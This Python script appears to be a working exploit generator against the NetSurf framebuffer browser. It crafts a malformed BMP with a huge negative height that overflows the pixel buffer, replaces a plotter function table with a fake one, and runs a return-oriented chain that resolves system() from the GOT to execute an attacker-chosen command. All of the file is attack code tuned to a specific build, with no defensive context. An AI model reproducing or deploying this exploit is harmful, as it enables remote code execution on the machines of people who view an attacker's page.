import sys, struct

# Payload for the attacker-page layout: the browser follows a 302 redirect to the
# image. Offsets below are relative to BUF, the decoded pixel buffer, and are
# measured on netsurf-fb 3.10-1+b3 with the layout that build produces.
base = int(sys.argv[1], 16); out = sys.argv[2]; cmd = sys.argv[3]
# 4 * rows must cover the distance from BUF up to the furthest written cell;
# the value is measured for this build and load path, not a constant of the bug.
rows = 160000

# PIE-relative gadgets.
G = {"pop_eax": 0x71db4, "pop_ecx": 0x19c6e, "pop_edx": 0x71c60, "pop_ebp": 0x1583c,
     "push_edx": 0x1e8aa, "mov_ecx_eax": 0x19edf1, "call_eax": 0x14019,
     "mov_eax_eax": 0xc5878, "add_eax_ebp": 0x45c87, "leave_ret": 0x25871}
g = dict((k, base + v) for k, v in G.items())
GOT = 0x43adcc
FOPEN_OFF = 0x73620
SYSTEM_OFF = 0x4c920
BSS = 0x493000

# The real plotter table entries, copied into the fake table: the redirect path
# flushes pending drawing through the same table before the bitmap call, so every
# slot has to stay valid.
tab = [0x241eb0, 0x242410, 0x2451f0, 0x241ed0, 0x2454b0, 0x241e80, 0x242c60,
       0x2434a0, 0x242990, 0x242a70, 0x245c20, 0x245fa0, 0x2455f0, 0x242a80,
       0x2456b0, 0x2450d0, 0x2453f0, 0x242f70, 0x243410, 0x2431d0, 0x242da0]

chain = []
b = cmd.encode() + b'\x00'
b = b + b'\x00' * ((4 - len(b) % 4) % 4)
for i in range(0, len(b), 4):
    chain += [g["pop_ecx"], (base + BSS + i) & 0xffffffff, g["pop_eax"],
              struct.unpack("<I", b[i:i + 4])[0], g["mov_ecx_eax"]]
chain += [g["pop_eax"], (base + GOT) & 0xffffffff, g["mov_eax_eax"], g["pop_ebp"],
          (SYSTEM_OFF - FOPEN_OFF) & 0xffffffff, g["add_eax_ebp"]]
chain += [g["call_eax"], (base + BSS) & 0xffffffff, 0xdeadbeef]

cells = {}
# OR 0x400 into the destination surface's plotter_fns: its value has bits 10
# clear, so the field becomes A = F + 0x400, a zeroed area of the heap.
FIELD, TABLE, LAND = 0x83e5c, 0x80f40, 0x8022c
cells[FIELD] = 0x400
# Fake table: copy all entries, slot 0x28 (bitmap) becomes leave; ret.
for i, v in enumerate(tab):
    cells[TABLE + 4 * i] = g["leave_ret"] if i == 10 else base + v
cells[TABLE + 0x54] = 0
# Two more field writes measured on this build: the surface fields the redirect
# path reads before reaching the bitmap call.
cells[0x7fdf4] = base + 0x1a537
cells[0x7fdfc] = base + 0x23b46b
for j, v in enumerate(chain):
    cells[LAND + 4 * j] = v

# BMP: width 1, height -0x40000001 (reversed, huge), BITFIELDS with identity masks.
# The sweep writes upward from BUF, so it reaches the surfaces above the buffer.
pix = rows * 4
size = 14 + 56 + 16 + pix
d = bytearray(size)
d[0:2] = b'BM'
struct.pack_into('<IHHI', d, 2, size, 0, 0, 14 + 56)
struct.pack_into('<IiiHHIIiiII', d, 14, 56, 1, -0x40000001, 1, 32, 3, pix, 0, 0, 0, 0)
struct.pack_into('<IIII', d, 54, 0xff, 0xff00, 0xff0000, 0xff000000)
for off, val in cells.items():
    assert off % 4 == 0 and off + 4 <= pix, hex(off)
    struct.pack_into('<I', d, 70 + off, val & 0xffffffff)
open(out, 'wb').write(d)
print('wrote', out, 'base', hex(base), 'cmd', cmd, 'chainlen', len(chain))
